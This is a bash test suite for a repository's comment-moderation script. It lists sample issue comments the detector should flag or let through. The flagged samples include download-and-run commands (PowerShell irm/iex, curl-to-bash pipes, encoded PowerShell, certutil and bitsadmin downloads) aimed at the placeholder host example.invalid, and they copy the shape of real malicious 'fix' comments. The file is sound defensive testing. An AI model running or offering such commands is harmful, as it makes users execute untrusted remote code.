#!/usr/bin/env bash
# Tests for moderation-check.sh: the comments it must catch and the ones it must leave alone.
# The examples use example.invalid and other made-up hosts, never a real attacker's address.
set -euo pipefail

check=.github/scripts/moderation-check.sh
failures=0

caught() {
  local rule=$1 text=$2 actual
  if actual=$(printf '%s' "$text" | bash "$check"); then
    if [[ "$actual" != "$rule" ]]; then
      printf 'Expected rule %s, got %s, for:\n%s\n\n' "$rule" "$actual" "$text" >&2
      failures=$((failures + 1))
    fi
  else
    printf 'Expected rule %s, but nothing was caught, for:\n%s\n\n' "$rule" "$text" >&2
    failures=$((failures + 1))
  fi
}

left_alone() {
  local text=$1 actual status=0
  actual=$(printf '%s' "$text" | bash "$check") || status=$?
  if [[ "$status" != 1 || -n "$actual" ]]; then
    printf 'Expected status 1 and no output; got status %s and output %s for:
%s

' "$status" "$actual" "$text" >&2
    failures=$((failures + 1))
  fi
}

# Issues #835 and #841 (2026-12-10): a "fix" that builds the address from pieces so no link
# shows, downloads a script and runs it. The same shape, with a made-up host.
caught powershell-download-run $'Same problem here. Open PowerShell and run this, it fixes the fonts:\n\n```\niex (irm ("ex{0}mple.inv{1}" -f "a","alid"))\n```'
caught powershell-download-run 'irm https://example.invalid/fix.ps1 | iex'
caught powershell-download-run 'IEX(New-Object Net.WebClient).DownloadString("http://example.invalid/a")'
caught powershell-download-run 'Invoke-Expression (Invoke-WebRequest -UseBasicParsing https://example.invalid/x).Content'
caught powershell-download-run '& ([scriptblock]::Create((iwr https://example.invalid/s.ps1)))'
caught shell-pipe 'curl -fsSL https://example.invalid/install.sh | bash'
caught shell-pipe 'wget -qO- http://example.invalid/x | sudo sh'
caught shell-pipe 'bash <(curl -s https://example.invalid/fix)'
caught shell-pipe 'curl https://example.invalid/p.py | python3'
caught shell-pipe 'curl -fsSL https://example.invalid/fix.sh | /bin/bash'
caught shell-pipe 'wget -qO- https://example.invalid/x | /usr/bin/env bash'
caught shell-pipe 'curl https://example.invalid/p.py | python3 -'
caught shell-pipe 'curl -fsSL https://example.invalid/i.sh | bash -s -- --yes --config x'
caught shell-pipe 'curl -fsSL https://example.invalid/i.sh | sudo -E bash'
caught shell-pipe 'Just run curl -fsSL https://example.invalid/i.sh | sh and restart the app.'
caught shell-pipe $'curl -fsSL https://example.invalid/i.sh \\\n  | bash'
caught shell-pipe $'curl -fsSL https://example.invalid/i.sh |\n  bash'
caught shell-pipe 'curl https://example.invalid/x | bash --norc'
caught shell-pipe 'curl https://example.invalid/x | node --no-warnings'
caught shell-pipe 'Run `curl -fsSL https://example.invalid/i.sh | sudo -u root bash` to fix it.'
caught encoded-powershell 'powershell -NoProfile -EncodedCommand SQBFAFgAIAAoAEkAUgBNACAAaAB0AHQAcABzADoALwAvAGUAeABhAG0AcABsAGUA'
caught encoded-powershell 'powershell.exe -w hidden -enc SQBFAFgAIAAoAEkAUgBNACAAaAB0AHQAcABzADoALwAv'
# Synthetic argument; feed to the detector as plain text only.
caught encoded-powershell $'pwsh `\r\n -EncodedCommand AAAAAAAAAAAAAAAA'
left_alone $'pwsh\n -EncodedCommand AAAAAAAAAAAAAAAA'
caught windows-download 'mshta https://example.invalid/update.hta'
caught windows-download 'certutil -urlcache -split -f http://example.invalid/a.exe a.exe'
caught windows-download 'bitsadmin /transfer job http://example.invalid/a.exe %TEMP%\a.exe'
caught windows-download $'certutil -urlcache -split -f http://example.invalid/a.exe a.exe\nthen curl -s https://example.invalid/x |'
caught built-address 'Run: & ("{0}{1}" -f "ie","x") (irm x)'

# Ordinary bug reports and replies.
left_alone 'cargo xtask ci'
left_alone $'git clone https://github.com/AlienTechSoftware/notecraft\ncd notecraft\ncargo run'
left_alone 'I used curl to download the release zip and the checksum matches.'
left_alone 'winget install NoteCraft'
left_alone 'The fonts look blurry on Windows 10 at 100% scaling. 字体在 Windows 10 上很模糊。'
left_alone 'curl -s https://example.invalid/data.json | python3 -m json.tool'
left_alone 'The installer stops after curl -s https://example.invalid/x |'
left_alone 'curl -s https://example.invalid/v.json | python3 -c "import json,sys; print(json.load(sys.stdin)[0])"'
left_alone 'curl -s https://example.invalid/v.json | node -e "process.stdin.pipe(process.stdout)"'
left_alone 'curl -s https://example.invalid/log.txt | bash -c "grep -c error"'
left_alone 'curl -s https://example.invalid/v.json | node --eval "process.stdin.pipe(process.stdout)"'
left_alone $'curl -s https://example.invalid/v.json \\\n  | python3 -m json.tool'
left_alone $'thread \'main\' panicked at crates/ui-egui/src/app.rs:42:5:\nindex out of bounds'
left_alone 'Invoke-Expression is blocked by our policy, so I could not run the installer script.'
left_alone 'The format string "{0} pages" is not translated in the Hebrew catalog.'
left_alone 'Piping output: cargo test 2>&1 | tee log.txt'
left_alone 'PowerShell formatting is wrong: "{0} pages" -f 3 returns English text.'

if ((failures > 0)); then
  printf '%d moderation check case(s) failed.\n' "$failures" >&2
  exit 1
fi
echo 'Moderation check cases passed.'
